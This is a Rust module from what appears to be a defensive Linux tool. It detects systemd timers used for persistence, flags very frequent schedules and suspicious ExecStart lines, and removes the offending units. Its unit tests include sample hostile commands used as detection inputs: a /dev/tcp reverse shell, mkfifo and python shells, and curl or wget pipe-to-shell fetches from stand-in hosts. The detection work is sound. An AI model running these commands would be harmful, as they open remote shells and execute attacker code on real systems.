//! Systemd timers used as persistence — an often-missed alternative to cron.
//!
//! Defenders frequently audit crontabs but overlook systemd timers, which can be
//! dropped in user or system unit directories and activated without any visible
//! crontab modification. A timer fires its paired `.service` file on a schedule;
//! the `ExecStart=` in that service file is where the backdoor payload lives.
//!
//! Two classes of findings are emitted:
//!
//! - **Critical**: a timer whose paired service has a suspicious `ExecStart=`
//!   (execution from `/tmp`, `/dev/shm`, fetch-and-exec, etc.). The unit is
//!   stopped, disabled, and both files are removed.
//! - **Medium**: a timer with a very short interval (< 60 seconds) even when the
//!   `ExecStart=` looks clean. Legitimate system timers rarely fire this often.

use std::path::{Path, PathBuf};

use crate::core::scan::{
    executes_from_volatile_dir, has_strong_reason, references_untrusted_dir, suspicious_matches,
};
use crate::core::{
    DefenderContext, DefenderError, Finding, Result, Severity, Verdict, collect_accounts,
    is_scored_unit, require_root,
};

/// System-level directories that may contain `.timer` units.
const SYSTEM_TIMER_DIRS: &[&str] = &[
    "/etc/systemd/system",
    "/run/systemd/system",
    "/usr/local/lib/systemd/system",
    "/usr/lib/systemd/system",
    "/lib/systemd/system",
    "/etc/systemd/user",
    "/usr/lib/systemd/user",
    "/root/.config/systemd/user",
];

/// Walk all known timer directories and check every `.timer` file found.
pub fn run(ctx: &DefenderContext) -> Result {
    if require_root().is_err() {
        ctx.emit(Finding::new(
            Severity::Medium,
            "systemd_timers",
            "Not running as root — systemd timer check skipped",
            "Run as root to review systemd timer and service unit files.",
        ));
        return Err(DefenderError::NotRoot);
    }

    ctx.log_msg("[+] Checking systemd timers...");

    let mut dirs: Vec<PathBuf> = SYSTEM_TIMER_DIRS.iter().map(PathBuf::from).collect();

    // Per-user ~/.config/systemd/user/ directories
    if let Ok(accounts) = collect_accounts() {
        for account in &accounts {
            dirs.push(account.home.join(".config/systemd/user"));
        }
    }

    // /lib is a symlink to /usr/lib on merged-/usr systems; scan each real
    // directory once.
    let mut seen = std::collections::HashSet::new();
    for dir in &dirs {
        if dir.is_dir() && seen.insert(dir.canonicalize().unwrap_or_else(|_| dir.clone())) {
            scan_timer_dir(ctx, dir);
        }
    }

    ctx.log_msg("[✓] Systemd timer check complete");
    Ok(())
}

// ── Directory walker ──────────────────────────────────────────────────────────

/// Scan a directory for `.timer` unit files and analyse each one.
fn scan_timer_dir(ctx: &DefenderContext, dir: &Path) {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };

    for entry in entries.flatten() {
        let timer_path = entry.path();
        let Some(file_name) = timer_path.file_name() else {
            continue;
        };
        let name_str = file_name.to_string_lossy();

        if !name_str.ends_with(".timer") {
            continue;
        }

        let Some(timer_content) =
            crate::core::scan::read_text_lossy(std::path::Path::new(&timer_path))
        else {
            continue;
        };

        let unit_name = name_str.to_string();

        // Check timer file for short intervals
        check_timer_interval(ctx, &timer_path, &timer_content, &unit_name);

        // The paired unit is `Unit=` when set, else `<stem>.service`, and it
        // may live in any unit directory, not only next to the timer.
        let service_stem = &name_str[..name_str.len() - ".timer".len()];
        let service_name =
            timer_target(&timer_content).unwrap_or_else(|| format!("{}.service", service_stem));
        let service_path = find_unit_file(dir, &service_name);

        if service_path.is_file()
            && let Some(svc_content) =
                crate::core::scan::read_text_lossy(std::path::Path::new(&service_path))
        {
            check_service_exec(ctx, &service_path, &svc_content, &timer_path, &unit_name);
        }
    }
}

/// The unit a timer activates, from its `Unit=` directive.
fn timer_target(content: &str) -> Option<String> {
    content
        .lines()
        .map(str::trim)
        .filter(|l| !l.starts_with('#'))
        .find_map(|l| l.strip_prefix("Unit="))
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
}

/// Locate unit file `name`, preferring the timer's own directory.
fn find_unit_file(timer_dir: &Path, name: &str) -> PathBuf {
    let local = timer_dir.join(name);
    if local.is_file() {
        return local;
    }
    SYSTEM_TIMER_DIRS
        .iter()
        .map(|d| Path::new(d).join(name))
        .find(|p| p.is_file())
        .unwrap_or(local)
}

// ── Timer interval checks ─────────────────────────────────────────────────────

/// Emit a Medium finding for any timer that fires more often than once a minute.
fn check_timer_interval(ctx: &DefenderContext, timer_path: &Path, content: &str, unit_name: &str) {
    for raw_line in content.lines() {
        let trimmed = raw_line.trim();
        if trimmed.starts_with('#') || trimmed.is_empty() {
            continue;
        }

        let Some(eq_pos) = trimmed.find('=') else {
            continue;
        };
        let key = trimmed[..eq_pos].trim();
        let val = trimmed[eq_pos + 1..].trim();

        match key {
            // Only these repeat. OnBootSec/OnStartupSec/OnActiveSec fire once
            // after an event, so a short value there is not "every N seconds".
            "OnUnitActiveSec" | "OnUnitInactiveSec" => {
                if let Some(secs) = parse_duration_secs(val)
                    && secs < 60
                {
                    ctx.log_msg(&format!(
                        "[!] Very frequent timer {}: {} = {} ({}s)",
                        unit_name, key, val, secs
                    ));
                    ctx.log_evidence_line(&timer_path.display().to_string(), trimmed);

                    ctx.emit(
                        Finding::new(
                            Severity::Medium,
                            "systemd_timers",
                            format!(
                                "Very frequent timer: {} ({} = {}, {}s interval)",
                                unit_name, key, val, secs
                            ),
                            format!(
                                "timer: {}\n{} = {}\ninterval_secs: {}",
                                timer_path.display(),
                                key,
                                val,
                                secs
                            ),
                        )
                        .with_path(timer_path.to_path_buf())
                        .with_context("unit", unit_name.to_string())
                        .with_context("interval_setting", format!("{} = {}", key, val))
                        .with_context("interval_secs", secs.to_string())
                        .with_verdict(
                            Verdict::Investigate,
                            format!(
                                "Timer {} fires every {} second(s). Legitimate system timers \
                                     rarely need sub-minute intervals. Verify this timer is \
                                     expected and check its paired service ExecStart.",
                                unit_name, secs
                            ),
                        ),
                    );
                }
            }
            "OnCalendar" if oncalendar_is_frequent(val) => {
                ctx.log_msg(&format!(
                    "[!] High-frequency OnCalendar timer {}: {}",
                    unit_name, val
                ));
                ctx.log_evidence_line(&timer_path.display().to_string(), trimmed);

                ctx.emit(
                    Finding::new(
                        Severity::Medium,
                        "systemd_timers",
                        format!(
                            "High-frequency calendar timer: {} (OnCalendar = {})",
                            unit_name, val
                        ),
                        format!("timer: {}\nOnCalendar = {}", timer_path.display(), val),
                    )
                    .with_path(timer_path.to_path_buf())
                    .with_context("unit", unit_name.to_string())
                    .with_context("OnCalendar", val.to_string())
                    .with_verdict(
                        Verdict::Investigate,
                        format!(
                            "Timer {} has a high-frequency OnCalendar expression ({}). \
                                 Investigate whether this schedule is expected.",
                            unit_name, val
                        ),
                    ),
                );
            }
            _ => {}
        }
    }
}

// ── Service ExecStart checks ──────────────────────────────────────────────────

/// Check a service unit for a suspicious `ExecStart=` line.
///
/// If found: log evidence, stop and disable the unit, then remove both the
/// `.service` and its paired `.timer` file.
fn check_service_exec(
    ctx: &DefenderContext,
    service_path: &Path,
    content: &str,
    timer_path: &Path,
    unit_name: &str,
) {
    for raw_line in content.lines() {
        let trimmed = raw_line.trim();
        if trimmed.starts_with('#') {
            continue;
        }

        let Some(exec_val) = trimmed.strip_prefix("ExecStart=") else {
            continue;
        };

        if !exec_is_suspicious(exec_val) {
            continue;
        }

        if !exec_is_removable(exec_val) {
            ctx.emit(
                Finding::new(
                    Severity::Medium,
                    "systemd_timers",
                    format!(
                        "Review timer service {} (ExecStart={})",
                        unit_name,
                        crate::core::truncate_chars(exec_val, 60)
                    ),
                    format!(
                        "timer: {}\nservice: {}\nExecStart: {}\nflags: {}\nremoved: false",
                        timer_path.display(),
                        service_path.display(),
                        exec_val,
                        suspicious_matches(exec_val).join(", ")
                    ),
                )
                .with_path(service_path.to_path_buf())
                .with_verdict(
                    Verdict::Investigate,
                    "Only weak patterns matched (a fetch, an inline interpreter, a home \
                     directory path), which legitimate timers use too, so nothing was \
                     stopped or removed. Disable it by hand if it is not expected.",
                ),
            );
            break;
        }

        let reasons = suspicious_matches(exec_val);
        let from_untrusted = references_untrusted_dir(exec_val);

        ctx.log_msg(&format!(
            "[!] CRITICAL: Suspicious ExecStart in timer service {}: {}",
            unit_name, exec_val
        ));
        ctx.log_evidence_line(&service_path.display().to_string(), trimmed);
        ctx.log_evidence_file(service_path);

        let svc_name = service_path
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        // The service the timer started may still be running (a long-lived
        // implant outlives its timer), so it is stopped too, unless it backs
        // a scored service.
        let scored = is_scored_unit(&svc_name);
        let mut stop: Vec<&str> = vec![unit_name];
        if !scored {
            stop.push(&svc_name);
        }

        // Stop and disable the timer in the manager that runs it: the system
        // instance, one user's instance, or (global user units) every user's.
        // `--global disable` only changes what future logins load: each user
        // manager already running keeps the timer until told to stop it.
        let scope = unit_scope(timer_path);
        let managers: Vec<String> = match &scope {
            UnitScope::System => Vec::new(),
            UnitScope::User(user) => vec![user.clone()],
            UnitScope::GlobalUser => running_user_managers(),
        };
        match &scope {
            UnitScope::System => {
                for unit in &stop {
                    ctx.run_remediation(&["systemctl", "stop", unit]);
                }
                ctx.run_remediation(&["systemctl", "disable", unit_name]);
            }
            UnitScope::User(user) => {
                let machine = format!("{user}@");
                for unit in &stop {
                    ctx.run_remediation(&["systemctl", "--user", "-M", &machine, "stop", unit]);
                }
                ctx.run_remediation(&["systemctl", "--user", "-M", &machine, "disable", unit_name]);
            }
            UnitScope::GlobalUser => {
                ctx.run_remediation(&["systemctl", "--global", "disable", unit_name]);
                for user in &managers {
                    let machine = format!("{user}@");
                    for unit in &stop {
                        ctx.run_remediation(&["systemctl", "--user", "-M", &machine, "stop", unit]);
                    }
                }
            }
        }

        // Remove both files -- unless the timer points at a scored service's
        // unit, in which case only the timer goes; the service file is left
        // for a human to repair.
        let svc_removed = if scored {
            ctx.log_msg(&format!(
                "[!] {} backs a scored service -- removing timer only, NOT the service file",
                svc_name
            ));
            false
        } else {
            ctx.remove_path_logged(service_path)
        };
        let tmr_removed = ctx.remove_path_logged(timer_path);
        // A user manager keeps a removed unit loaded until it reloads.
        if scope == UnitScope::System {
            ctx.run_remediation(&["systemctl", "daemon-reload"]);
        }
        for user in &managers {
            let machine = format!("{user}@");
            ctx.run_remediation(&["systemctl", "--user", "-M", &machine, "daemon-reload"]);
        }

        let flag_summary = if reasons.is_empty() {
            format!(
                "execution from untrusted directory ({})",
                exec_val.split('/').take(3).collect::<Vec<_>>().join("/")
            )
        } else {
            reasons.join(", ")
        };

        ctx.emit(
            Finding::new(
                Severity::Critical,
                "systemd_timers",
                format!(
                    "Backdoor timer service REMOVED: {} (ExecStart={})",
                    unit_name,
                    crate::core::truncate_chars(exec_val, 60),
                ),
                format!(
                    "timer: {}\nservice: {}\nExecStart: {}\nflags: {}\nuntrusted_dir: {}\n\
                     service_removed: {}\ntimer_removed: {}",
                    timer_path.display(),
                    service_path.display(),
                    exec_val,
                    flag_summary,
                    from_untrusted,
                    svc_removed,
                    tmr_removed,
                ),
            )
            .with_path(service_path.to_path_buf())
            .with_context("unit", unit_name.to_string())
            .with_context("ExecStart", exec_val.to_string())
            .with_context("flags", flag_summary.clone())
            .with_context("service_removed", svc_removed.to_string())
            .with_context("timer_removed", tmr_removed.to_string())
            .with_verdict(
                Verdict::Remove,
                format!(
                    "Timer service {} had a suspicious ExecStart [{}]. \
                     The unit was stopped, disabled, and both the .service and .timer \
                     files were removed. Evidence and proof logged.",
                    unit_name, flag_summary,
                ),
            ),
        );

        // Only process the first suspicious ExecStart per service file.
        break;
    }
}

/// Login names whose user manager (`user@<uid>.service`) is running: every
/// manager a global user unit under /etc or /usr is loaded in.
fn running_user_managers() -> Vec<String> {
    let listing = std::process::Command::new("systemctl")
        .args([
            "list-units",
            "--type=service",
            "--state=running",
            "--no-legend",
            "--plain",
            "user@*.service",
        ])
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default();
    user_manager_uids(&listing)
        .into_iter()
        .filter_map(|uid| {
            nix::unistd::User::from_uid(nix::unistd::Uid::from_raw(uid))
                .ok()
                .flatten()
                .map(|u| u.name)
        })
        .collect()
}

/// UIDs of the `user@<uid>.service` units in `systemctl list-units` output.
/// Template instances of other units (`user-runtime-dir@`) are not managers.
fn user_manager_uids(listing: &str) -> Vec<u32> {
    listing
        .lines()
        .filter_map(|l| {
            l.split_whitespace()
                .next()?
                .strip_prefix("user@")?
                .strip_suffix(".service")?
                .parse()
                .ok()
        })
        .collect()
}

/// Which systemd manager a unit file belongs to.
#[derive(Debug, PartialEq, Eq)]
enum UnitScope {
    /// The system instance (`systemctl`).
    System,
    /// One account's user instance (`systemctl --user -M <user>@`).
    User(String),
    /// Shared user units under /etc or /usr (`systemctl --global`).
    GlobalUser,
}

/// Decide the manager for a unit at `path`.
fn unit_scope(path: &Path) -> UnitScope {
    let p = path.to_string_lossy();
    if p.starts_with("/etc/systemd/user/") || p.contains("/lib/systemd/user/") {
        return UnitScope::GlobalUser;
    }
    if p.contains("/.config/systemd/user/") {
        let home = p.split("/.config/systemd/user/").next().unwrap_or("");
        if let Ok(accounts) = collect_accounts()
            && let Some(a) = accounts
                .iter()
                .find(|a| a.home.to_string_lossy().trim_end_matches('/') == home)
        {
            return UnitScope::User(a.name.clone());
        }
    }
    UnitScope::System
}

// ── Detection helpers ─────────────────────────────────────────────────────────

/// Whether a suspicious ExecStart is strong enough to stop the timer and
/// quarantine its files: a strong pattern or a volatile-directory binary.
fn exec_is_removable(val: &str) -> bool {
    let cmd = val.trim_start_matches(['-', '@', ':', '+', '!']);
    has_strong_reason(&suspicious_matches(val)) || executes_from_volatile_dir(cmd, &|_| false)
}

/// Return true if the `ExecStart` value looks suspicious (untrusted paths or bad patterns).
fn exec_is_suspicious(val: &str) -> bool {
    !suspicious_matches(val).is_empty() || references_untrusted_dir(val)
}

/// Detect an `OnCalendar=` value that fires more than once a minute.
///
/// Handles:
/// - `*:*:*` (every second)
/// - `*:*:00/N` (every N seconds, N < 60)
fn oncalendar_is_frequent(val: &str) -> bool {
    // *:*:* means every second
    if val.contains("*:*:*") {
        return true;
    }
    // Look for the seconds field after *:*: with a step divisor
    if let Some(pos) = val.rfind("*:*:") {
        let seconds_part = &val[pos + 4..];
        if let Some(slash_pos) = seconds_part.find('/') {
            // Grab the number after the slash, stopping at non-digit chars
            let n_str: String = seconds_part[slash_pos + 1..]
                .chars()
                .take_while(|c| c.is_ascii_digit())
                .collect();
            if let Ok(n) = n_str.parse::<u64>() {
                return n < 60;
            }
        }
    }
    false
}

/// Parse a systemd time span string into total seconds.
///
/// Handles single-component values (`10s`, `5m`, `1h`, `2min`) and simple
/// multi-component values (`1h 30m`). Returns `None` if the string cannot be
/// parsed at all.
fn parse_duration_secs(s: &str) -> Option<u64> {
    let s = s.trim();
    let mut total: u64 = 0;
    let mut found_any = false;

    for part in s.split_whitespace() {
        if let Some(secs) = parse_duration_part(part) {
            total = total.saturating_add(secs);
            found_any = true;
        }
    }

    if found_any { Some(total) } else { None }
}

/// Seconds for a single component like `10s`, `5min`, `2h`, `1.5s`,
/// `10sec`, or a glued compound like `1h30m`. Sub-second units count as 0.
fn parse_duration_part(s: &str) -> Option<u64> {
    // Glued compound: split at every digit run.
    let mut total = 0f64;
    let mut found = false;
    let mut rest = s;
    while !rest.is_empty() {
        let num_end = rest
            .find(|c: char| !(c.is_ascii_digit() || c == '.'))
            .unwrap_or(rest.len());
        if num_end == 0 {
            return None;
        }
        let n: f64 = rest[..num_end].parse().ok()?;
        let after = &rest[num_end..];
        let unit_end = after
            .find(|c: char| c.is_ascii_digit())
            .unwrap_or(after.len());
        let unit = &after[..unit_end];
        let mult = match unit {
            "" | "s" | "sec" | "second" | "seconds" => 1.0,
            "ms" | "msec" | "us" | "usec" | "ns" | "nsec" => 0.0,
            "m" | "min" | "minute" | "minutes" => 60.0,
            "h" | "hr" | "hour" | "hours" => 3600.0,
            "d" | "day" | "days" => 86400.0,
            "w" | "week" | "weeks" => 604800.0,
            _ => return None,
        };
        if unit.is_empty() && !after.is_empty() {
            return None;
        }
        total += n * mult;
        found = true;
        rest = &after[unit_end..];
    }
    found.then_some(total as u64)
}

// ── Tests ─────────────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_strong_execstarts_are_removable() {
        assert!(exec_is_removable("/tmp/.x/beacon"));
        assert!(exec_is_removable(
            "/bin/bash -c 'bash -i >& /dev/tcp/1.2.3.4/9 0>&1'"
        ));
        assert!(!exec_is_removable(
            "/usr/bin/curl -fsS https://hc.example/ping"
        ));
        assert!(!exec_is_removable("/home/deploy/bin/report.sh"));
    }

    // Duration parsing

    #[test]
    fn seconds_suffix_parsed() {
        assert_eq!(parse_duration_secs("10s"), Some(10));
        assert_eq!(parse_duration_secs("59s"), Some(59));
        assert_eq!(parse_duration_secs("60s"), Some(60));
    }

    #[test]
    fn minutes_suffix_parsed() {
        assert_eq!(parse_duration_secs("5m"), Some(300));
        assert_eq!(parse_duration_secs("2min"), Some(120));
        assert_eq!(parse_duration_secs("1min"), Some(60));
    }

    #[test]
    fn hours_suffix_parsed() {
        assert_eq!(parse_duration_secs("1h"), Some(3600));
        assert_eq!(parse_duration_secs("2h"), Some(7200));
    }

    #[test]
    fn days_suffix_parsed() {
        assert_eq!(parse_duration_secs("1d"), Some(86400));
    }

    #[test]
    fn bare_number_is_seconds() {
        assert_eq!(parse_duration_secs("10"), Some(10));
        assert_eq!(parse_duration_secs("60"), Some(60));
    }

    #[test]
    fn compound_duration_summed() {
        assert_eq!(parse_duration_secs("1h 30m"), Some(3600 + 1800));
        assert_eq!(parse_duration_secs("2h 15m 30s"), Some(7200 + 900 + 30));
    }

    #[test]
    fn subsecond_units_map_to_zero() {
        assert_eq!(parse_duration_secs("500ms"), Some(0));
        assert_eq!(parse_duration_secs("100us"), Some(0));
    }

    #[test]
    fn short_interval_detected() {
        assert!(parse_duration_secs("10s").map(|s| s < 60).unwrap_or(false));
        assert!(parse_duration_secs("30").map(|s| s < 60).unwrap_or(false));
        assert!(!parse_duration_secs("5m").map(|s| s < 60).unwrap_or(true));
        assert!(!parse_duration_secs("1h").map(|s| s < 60).unwrap_or(true));
    }

    #[test]
    fn unrecognised_value_returns_none() {
        assert!(parse_duration_secs("daily").is_none());
        assert!(parse_duration_secs("").is_none());
    }

    // ExecStart suspicious detection

    #[test]
    fn tmp_exec_is_suspicious() {
        assert!(exec_is_suspicious("/tmp/backdoor"));
        assert!(exec_is_suspicious("/dev/shm/payload.sh"));
        assert!(exec_is_suspicious("/var/tmp/.hidden"));
    }

    #[test]
    fn fetch_and_exec_is_suspicious() {
        assert!(exec_is_suspicious("bash -c 'curl http://c2/x | sh'"));
        assert!(exec_is_suspicious(
            "/usr/bin/wget -O- http://evil.test | bash"
        ));
    }

    #[test]
    fn legitimate_exec_is_clean() {
        assert!(!exec_is_suspicious("/usr/bin/systemd-tmpfiles --clean"));
        assert!(!exec_is_suspicious("/usr/lib/apt/apt.systemd.daily"));
        assert!(!exec_is_suspicious(
            "/usr/sbin/logrotate /etc/logrotate.conf"
        ));
    }

    // OnCalendar frequency

    #[test]
    fn every_second_is_frequent() {
        assert!(oncalendar_is_frequent("*:*:*"));
    }

    #[test]
    fn every_5_seconds_is_frequent() {
        assert!(oncalendar_is_frequent("*:*:00/5"));
        assert!(oncalendar_is_frequent("*:*:*/30"));
    }

    #[test]
    fn daily_and_weekly_are_not_frequent() {
        assert!(!oncalendar_is_frequent("daily"));
        assert!(!oncalendar_is_frequent("weekly"));
        assert!(!oncalendar_is_frequent("Mon *-*-* 04:00:00"));
    }

    #[test]
    fn hourly_is_not_frequent() {
        assert!(!oncalendar_is_frequent("hourly"));
        assert!(!oncalendar_is_frequent("*:00:00"));
    }

    // parse_duration_part edge cases

    #[test]
    fn parse_duration_part_min_before_m() {
        // "2min" must not be parsed as "2mi" + 'n' suffix — the min-before-m rule.
        assert_eq!(parse_duration_part("2min"), Some(120));
        assert_eq!(parse_duration_part("1min"), Some(60));
    }

    #[test]
    fn parse_duration_part_unknown_suffix_returns_none() {
        assert!(parse_duration_part("5x").is_none());
        assert!(parse_duration_part("abc").is_none());
        assert!(parse_duration_part("").is_none());
    }

    #[test]
    fn parse_duration_part_all_suffixes() {
        assert_eq!(parse_duration_part("1s"), Some(1));
        assert_eq!(parse_duration_part("1m"), Some(60));
        assert_eq!(parse_duration_part("1h"), Some(3600));
        assert_eq!(parse_duration_part("1d"), Some(86400));
        assert_eq!(parse_duration_part("10ms"), Some(0));
        assert_eq!(parse_duration_part("10us"), Some(0));
    }

    // Additional parse_duration_secs tests

    #[test]
    fn compound_with_subsecond() {
        // 1m 500ms = 60 + 0 = 60 total
        assert_eq!(parse_duration_secs("1m 500ms"), Some(60));
    }

    #[test]
    fn whitespace_only_returns_none() {
        assert!(parse_duration_secs("   ").is_none());
    }

    #[test]
    fn bare_zero_is_zero_seconds() {
        assert_eq!(parse_duration_secs("0"), Some(0));
        assert_eq!(parse_duration_secs("0s"), Some(0));
    }

    // exec_is_suspicious additional cases

    #[test]
    fn python_inline_is_suspicious() {
        assert!(exec_is_suspicious(
            "python3 -c 'import os; os.system(\"bash\")'"
        ));
    }

    #[test]
    fn mkfifo_reverse_shell_is_suspicious() {
        assert!(exec_is_suspicious(
            "/bin/sh -c 'mkfifo /tmp/f; cat /tmp/f | /bin/sh -i'"
        ));
    }

    #[test]
    fn standard_system_paths_are_clean() {
        assert!(!exec_is_suspicious("/usr/bin/fwupdmgr refresh"));
        assert!(!exec_is_suspicious("/usr/lib/systemd/systemd-update-done"));
        assert!(!exec_is_suspicious("/usr/sbin/anacron -s"));
    }

    // oncalendar edge cases

    #[test]
    fn oncalendar_step_of_exactly_60_is_not_frequent() {
        // n=60 → not < 60
        assert!(!oncalendar_is_frequent("*:*:00/60"));
    }

    #[test]
    fn oncalendar_step_59_is_frequent() {
        assert!(oncalendar_is_frequent("*:*:00/59"));
    }

    #[test]
    fn oncalendar_step_1_is_frequent() {
        assert!(oncalendar_is_frequent("*:*:00/1"));
    }

    #[test]
    fn more_duration_spellings_parse() {
        assert_eq!(parse_duration_secs("10sec"), Some(10));
        assert_eq!(parse_duration_secs("1h30m"), Some(5400));
        assert_eq!(parse_duration_secs("1.5min"), Some(90));
        assert_eq!(parse_duration_secs("250msec"), Some(0));
        assert!(parse_duration_secs("soon").is_none());
    }

    #[test]
    fn unit_directive_names_the_paired_service() {
        assert_eq!(
            timer_target("[Timer]\nOnCalendar=*:*:*\nUnit=innocent.service\n"),
            Some("innocent.service".into())
        );
        assert_eq!(timer_target("[Timer]\nOnBootSec=5\n"), None);
    }

    #[test]
    fn running_user_managers_are_read_from_list_units() {
        let listing = "user@0.service loaded active running User Manager for UID 0\n\
                       user@1000.service loaded active running User Manager for UID 1000\n\
                       user-runtime-dir@1000.service loaded active exited User Runtime Directory\n\
                       user@x.service loaded active running junk\n";
        assert_eq!(user_manager_uids(listing), vec![0, 1000]);
        assert!(user_manager_uids("").is_empty());
    }

    #[test]
    fn unit_scope_by_location() {
        assert_eq!(
            unit_scope(Path::new("/etc/systemd/system/x.timer")),
            UnitScope::System
        );
        assert_eq!(
            unit_scope(Path::new("/etc/systemd/user/x.timer")),
            UnitScope::GlobalUser
        );
        assert_eq!(
            unit_scope(Path::new("/usr/lib/systemd/user/x.timer")),
            UnitScope::GlobalUser
        );
        assert_eq!(
            unit_scope(Path::new("/root/.config/systemd/user/x.timer")),
            UnitScope::User("root".into())
        );
    }
}
